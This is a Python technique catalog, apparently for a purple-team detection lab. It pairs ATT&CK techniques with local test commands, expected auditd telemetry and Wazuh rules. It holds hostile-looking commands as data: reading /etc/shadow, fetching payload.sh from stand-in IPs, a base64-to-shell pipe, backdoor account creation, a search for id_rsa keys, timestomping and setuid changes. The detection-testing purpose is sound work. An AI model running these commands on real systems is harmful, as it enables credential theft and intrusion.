"""Technique catalog for the offensive engine.

Every payload runs on THIS host as the user the offensive service runs as (analyst,
not root), so privileged steps fail but are still attempted. The attempt is what
the sensors see. Payloads only touch decoy files under /tmp and clean up after
themselves. Each entry also documents the expected telemetry and detection so
the HUD can show the full purple team loop.

`expected_result`: "success", or "denied" when the attempt is supposed to fail (not root, wrong
user). A denied attempt is still an attack the sensors should see.
Techniques you choose to keep undetected are listed in rules/gap_decisions.yml (managed from
the Validation HUD), not here.
`requires`: what must be in place for the attack to produce telemetry (see /api/preflight).

`sample_argv` lists the processes (argv) the payload starts. They're what auditd records,
so the validator uses them to build realistic test events for AI-drafted rules.
`variant_argv` are other ways an attacker does the same thing; a good rule catches them
too (a rule that only matches the exact sample is overfitted).
None = the telemetry isn't a process start (e.g. an sshd log line).
"""

TECHNIQUES = [
    {
        "id": "T1082", "name": "System Information Discovery", "tactic": "Discovery",
        "command": "cat /etc/os-release && uname -a",
        "description": "Reads the OS release file and kernel version, a typical first step after landing on a host.",
        "telemetry": "auditd execve: cat /etc/os-release, uname -a",
        "detection": "Wazuh 100201 / 100200 (level 3); 100203 if part of a discovery burst",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["cat", "/etc/os-release"], ["uname", "-a"]],
        "variant_argv": [["uname", "-r"], ["hostnamectl"], ["cat", "/proc/version"]],
    },
    {
        "id": "T1033", "name": "System Owner/User Discovery", "tactic": "Discovery",
        "command": "whoami && id && who",
        "description": "Checks which account the attacker is running as and who else is logged in.",
        "telemetry": "auditd execve: whoami, id, who",
        "detection": "Wazuh 100202 (level 3); 100203 burst when combined with T1082",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["whoami"], ["id"], ["who"]],
        "variant_argv": [["id", "-un"], ["w"], ["logname"]],
    },
    {
        # Kept undetected by default (rules/gap_decisions.yml): the validation self-check's known gap.
        "id": "T1049", "name": "System Network Connections Discovery", "tactic": "Discovery",
        "command": "ss -tan",
        "description": ("Lists this PC's TCP connections, like an attacker mapping what the host talks to. "
                        "Kept undetected by default as the validation self-check's known gap; you can review "
                        "the proposed rule on the Validation HUD and add it if you change your mind."),
        "telemetry": "auditd execve: ss -tan",
        "detection": "None by default (accepted gap): admins and scripts run ss/netstat constantly",
        "expected_result": "success",
        "requires": [],
        "sample_argv": [["ss", "-tan"]],
        "variant_argv": [["ss", "-tunap"], ["netstat", "-tan"]],
    },
    {
        "id": "T1046", "name": "Network Service Discovery", "tactic": "Discovery", "scope": "network",
        "command": "nmap -sT -p 22,80,443,8080 {target}",
        "description": "TCP connect scan of a few ports on the target (no root needed).",
        "telemetry": "auditd execve: nmap",
        "detection": "Wazuh 100210 (level 8)",
        "expected_result": "success",
        "requires": ["auditd", "nmap"],
        "sample_argv": [["nmap", "-sT", "-p", "22,80,443,8080", "127.0.0.1"]],
        "variant_argv": [["nmap", "-sS", "-p-", "10.0.0.0/24"], ["nc", "-zv", "10.0.0.5", "1-1024"]],
    },
    {
        "id": "T1552.001", "name": "Unsecured Credentials: Credentials In Files", "tactic": "Credential Access",
        "command": ('D=$(mktemp -d /tmp/purple_decoy.XXXXXX) && '
                    "printf 'db_user=lab\\ndb_password=NotARealSecret\\n' > \"$D/app.conf\" && "
                    'grep -rnI password "$D"; rm -rf "$D"'),
        "description": "Searches a decoy config directory for the word 'password' (never your real files).",
        "telemetry": "auditd execve: grep -rnI password /tmp/purple_decoy.<random>",
        "detection": "Wazuh 100220 (level 7); 100221 (level 10) if run against /etc, /home, /root",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["grep", "-rnI", "password", "/tmp/purple_decoy"]],
        "variant_argv": [["grep", "-ri", "secret", "/home/analyst"], ["rg", "-i", "api_key", "/srv"]],
    },
    {
        "id": "T1003.008", "name": "OS Credential Dumping: /etc/passwd and /etc/shadow", "tactic": "Credential Access",
        "command": "cat /etc/shadow",
        "description": "Tries to read the password hash file. Fails without root, but the attempt is the signal.",
        "telemetry": "auditd execve: cat /etc/shadow",
        "detection": "Wazuh 100230 (level 10)",
        "expected_result": "denied",
        "denied_reason": "Permission denied: the offensive service isn't root. The attempt is still logged.",
        "requires": ["auditd"],
        "sample_argv": [["cat", "/etc/shadow"]],
        "variant_argv": [["cp", "/etc/shadow", "/tmp/s"], ["head", "/etc/shadow"]],
    },
    {
        "id": "T1136.001", "name": "Create Account: Local Account", "tactic": "Persistence",
        "command": "useradd purple_lab_user",
        "description": "Tries to add a local account for persistence. Fails without root; the attempt is logged.",
        "telemetry": "auditd execve: useradd purple_lab_user",
        "detection": "Wazuh 100240 (level 8)",
        "expected_result": "denied",
        "denied_reason": "Permission denied: only root can add users. The attempt is still logged.",
        "requires": ["auditd"],
        "sample_argv": [["useradd", "purple_lab_user"]],
        "variant_argv": [["adduser", "backdoor"], ["useradd", "-m", "svc_update"]],
    },
    {
        "id": "T1140", "name": "Deobfuscate/Decode Files or Information", "tactic": "Stealth",
        "command": "echo ZWNobyBwdXJwbGUtdGVhbS1zZWxmdGVzdA== | base64 -d | sh",
        "description": "Decodes a base64 blob and pipes it to a shell (decodes to 'echo purple-team-selftest').",
        "telemetry": "auditd execve: base64 -d (the decoded command itself is hidden inside the pipe)",
        "detection": "Wazuh 100250 (level 6)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["base64", "-d"]],
        "variant_argv": [["base64", "--decode"], ["base64", "-di"]],
    },
    {
        "id": "T1105", "name": "Ingress Tool Transfer", "tactic": "Command and Control",
        "command": ('F=$(mktemp /tmp/purple_tool.XXXXXX) && '
                    'wget -q http://127.0.0.1:8080/dashboard.html -O "$F" && ls -l "$F"; rm -f "$F"'),
        "description": "Downloads a 'tool' into /tmp (from the local HUD server, so no internet needed).",
        "telemetry": "auditd execve: wget ... -O /tmp/purple_tool.<random>",
        "detection": "Wazuh 100270 (level 8)",
        "expected_result": "success",
        "requires": ["auditd", "hud"],
        "sample_argv": [["wget", "-q", "http://127.0.0.1:8080/dashboard.html", "-O", "/tmp/purple_tool.bin"]],
        "variant_argv": [["curl", "-s", "-o", "/tmp/payload.sh", "http://203.0.113.7/payload.sh"], ["wget", "http://198.51.100.9/x", "-O", "/dev/shm/x"]],
    },
    {
        "id": "T1070.004", "name": "Indicator Removal: File Deletion", "tactic": "Stealth",
        # Own directory per run: shred -u renames the file to 000..0, 000..1 in its directory
        # before deleting, and parallel runs in a shared /tmp collide on those names.
        "command": 'D=$(mktemp -d /tmp/purple_artifact.XXXXXX) && echo decoy > "$D/artifact.log" && shred -u "$D/artifact.log"; rmdir "$D"',
        "description": "Creates a decoy artifact and securely wipes it with shred.",
        "telemetry": "auditd execve: shred -u /tmp/purple_artifact.<random>/artifact.log",
        "detection": "Wazuh 100260 (level 7)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["shred", "-u", "/tmp/purple_artifact.log"]],
        "variant_argv": [["shred", "-zu", "/var/tmp/notes.txt"]],
    },
    {
        "id": "T1110.001", "name": "Brute Force: Password Guessing", "tactic": "Credential Access",
        "command": ("ssh -o BatchMode=yes -o ConnectTimeout=3 -o StrictHostKeyChecking=no "
                    "-o UserKnownHostsFile=/dev/null invalid_user@{target} true"),
        "description": "Login attempt with a non-existent user against the target's SSH server.", "scope": "network",
        "telemetry": "sshd 'Invalid user' line in /var/log/auth.log (needs the localhost SSH server)",
        "detection": "Wazuh built-in 5710 (level 5); 5712 brute force after 8 attempts in 120s",
        "expected_result": "denied",
        "denied_reason": "Login refused for the non-existent user (that's the point). sshd logs the attempt.",
        "requires": ["sshd"],
        "sample_argv": None,
        "variant_argv": None,
    },

    # ---- Execution -------------------------------------------------------------
    {
        "id": "T1059.006", "name": "Command and Scripting Interpreter: Python", "tactic": "Execution",
        "command": ('F=$(mktemp /tmp/purple_py.XXXXXX.py) && echo \'print("purple-team-selftest")\' > "$F" && '
                    'python3 "$F"; rm -f "$F"'),
        "description": "Drops a small Python script in /tmp and runs it, the way a dropped payload executes.",
        "telemetry": "auditd execve: python3 /tmp/purple_py.<random>.py",
        "detection": "Wazuh built-in 92601 (level 6): python script executed from /tmp",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["python3", "/tmp/purple_py.ABC.py"]],
        "variant_argv": [["python3", "/tmp/stage2.py"], ["python3", "/tmp/.hidden/x.py"]],
    },

    # ---- Discovery -------------------------------------------------------------
    {
        "id": "T1057", "name": "Process Discovery", "tactic": "Discovery",
        "command": "ps aux | head -n 5 && pgrep -a sshd",
        "description": "Lists running processes to see what's on the host and who else is active.",
        "telemetry": "auditd execve: ps aux, pgrep",
        "detection": "Wazuh built-in 92604 (ps aux); 100281 (ps -ef / top); 100280 (pgrep / pstree)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["ps", "aux"]],
        "variant_argv": [["ps", "-ef"], ["pgrep", "-a", "sshd"]],
    },
    {
        "id": "T1083", "name": "File and Directory Discovery", "tactic": "Discovery",
        "command": "find /etc -maxdepth 2 -name '*.conf' 2>/dev/null | head -n 5 && ls -laR /etc/cron.d 2>/dev/null",
        "description": "Searches the filesystem for interesting files and lists directories recursively.",
        "telemetry": "auditd execve: find /etc, ls -laR",
        "detection": "Wazuh 100282 (find / locate), 100283 (recursive ls -R)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["find", "/etc", "-name", "*.conf"]],
        "variant_argv": [["ls", "-laR", "/etc/cron.d"], ["find", "/home", "-name", "id_rsa"]],
    },
    {
        "id": "T1087.001", "name": "Account Discovery: Local Account", "tactic": "Discovery",
        "command": "getent passwd | tail -n 5 && cat /etc/passwd | tail -n 3",
        "description": "Enumerates the other local accounts on the host (who else could be targeted).",
        "telemetry": "auditd execve: getent passwd, cat /etc/passwd",
        "detection": "Wazuh 100284 (getent passwd/group/shadow), 100285 (reading /etc/passwd or /etc/group)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["getent", "passwd"]],
        "variant_argv": [["cat", "/etc/passwd"], ["getent", "group"]],
    },
    {
        "id": "T1016", "name": "System Network Configuration Discovery", "tactic": "Discovery",
        "command": "ip addr && ip route && cat /etc/resolv.conf",
        "description": "Reads the host's IP addresses, routes and DNS config to map the network it sits on.",
        "telemetry": "auditd execve: ip addr, ip route",
        "detection": "Wazuh 100287 (ip addr/route/link), 100286 (ifconfig / route). ss/netstat belong to T1049",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["ip", "addr"]],
        "variant_argv": [["ip", "route"], ["ip", "link"]],
    },
    {
        "id": "T1518.001", "name": "Software Discovery: Security Software Discovery", "tactic": "Discovery",
        "command": "systemctl status wazuh-agent auditd 2>/dev/null | head -n 5; which auditd 2>/dev/null",
        "description": "Checks which security tools (EDR, auditd, firewall) are running, to plan evasion.",
        "telemetry": "auditd execve: systemctl status wazuh-agent, which auditd",
        "detection": "Wazuh 100288 (level 5): querying a known security service / tool",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["systemctl", "status", "wazuh-agent"]],
        "variant_argv": [["which", "auditd"], ["systemctl", "status", "auditd"]],
    },

    # ---- Persistence -----------------------------------------------------------
    {
        "id": "T1053.003", "name": "Scheduled Task/Job: Cron", "tactic": "Persistence",
        # Backs up the current crontab, installs a harmless line, verifies, then restores it.
        "command": ('B=$(mktemp) && crontab -l > "$B" 2>/dev/null; E=$(mktemp /tmp/purple_cron.XXXXXX) && cp "$B" "$E" && '
                    'echo "* * * * * /bin/true # purple-team-selftest" >> "$E" && crontab "$E" && '
                    'crontab -l | grep -c purple-team-selftest; '
                    'if [ -s "$B" ]; then crontab "$B"; else crontab -r 2>/dev/null; fi; rm -f "$B" "$E"'),
        "description": "Installs a cron job for persistence (backs up and restores your real crontab around it).",
        "telemetry": "auditd execve: crontab /tmp/purple_cron.<random>",
        "detection": "Wazuh 100290 (level 8): crontab installed/edited (crontab -l alone is ignored)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["crontab", "/tmp/purple_cron.ABC"]],
        "variant_argv": [["crontab", "-e"], ["crontab", "-r"]],
    },

    # ---- Collection ------------------------------------------------------------
    {
        "id": "T1560.001", "name": "Archive Collected Data: Archive via Utility", "tactic": "Collection",
        "command": ('F=$(mktemp /tmp/purple_loot.XXXXXX.tgz) && tar czf "$F" /etc/hostname /etc/os-release 2>/dev/null && '
                    'ls -l "$F"; rm -f "$F"'),
        "description": "Bundles files from a sensitive directory into an archive, the step before exfiltration.",
        "telemetry": "auditd execve: tar czf /tmp/... /etc/hostname",
        "detection": "Wazuh 100291 (level 6): archiving /etc, /root, /home, /var/log or /var/www",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["tar", "czf", "/tmp/a.tgz", "/etc/hostname"]],
        "variant_argv": [["tar", "czf", "/tmp/b.tgz", "/var/log"], ["zip", "-r", "/tmp/c.zip", "/home/analyst"]],
    },

    # ---- Stealth ---------------------------------------------------------------
    {
        "id": "T1070.006", "name": "Indicator Removal: Timestomp", "tactic": "Stealth",
        "command": ('F=$(mktemp /tmp/purple_ts.XXXXXX) && touch -d "2020-01-01 00:00:00" "$F" && '
                    'stat -c "%n %y" "$F"; rm -f "$F"'),
        "description": "Back-dates a file's timestamps so the artifact blends in with old files.",
        "telemetry": "auditd execve: touch -d 2020-01-01 /tmp/purple_ts.<random>",
        "detection": "Wazuh 100292 (level 7): touch with -d / -t / -r (timestamp modification)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["touch", "-d", "2020-01-01", "/tmp/x"]],
        "variant_argv": [["touch", "-t", "202001010000", "/tmp/x"], ["touch", "-r", "/etc/hostname", "/tmp/x"]],
    },

    # ---- Privilege Escalation --------------------------------------------------
    {
        "id": "T1548.001", "name": "Abuse Elevation Control Mechanism: Setuid and Setgid", "tactic": "Privilege Escalation",
        "command": ('F=$(mktemp /tmp/purple_suid.XXXXXX) && cp /bin/true "$F" && chmod u+s "$F" && '
                    'ls -l "$F" | cut -c1-11; rm -f "$F"'),
        "description": "Sets the setuid bit on a binary, the classic trick to keep root once you have it.",
        "telemetry": "auditd execve: chmod u+s /tmp/purple_suid.<random>",
        "detection": "Wazuh 100293 (level 7): chmod setting the setuid/setgid bit",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["chmod", "u+s", "/tmp/x"]],
        "variant_argv": [["chmod", "4755", "/tmp/x"], ["chmod", "g+s", "/tmp/d"]],
    },
]

for _t in TECHNIQUES:
    _t.setdefault("scope", "host")        # "host" = runs on the machine; "network" = runs against a target IP

CATALOG = {t["id"]: t for t in TECHNIQUES}


class OffensiveCommandGenerator:
    async def generate_command(self, technique_id: str) -> dict:
        technique = CATALOG.get(technique_id)
        if not technique:
            raise KeyError(technique_id)
        return {"command": technique["command"]}
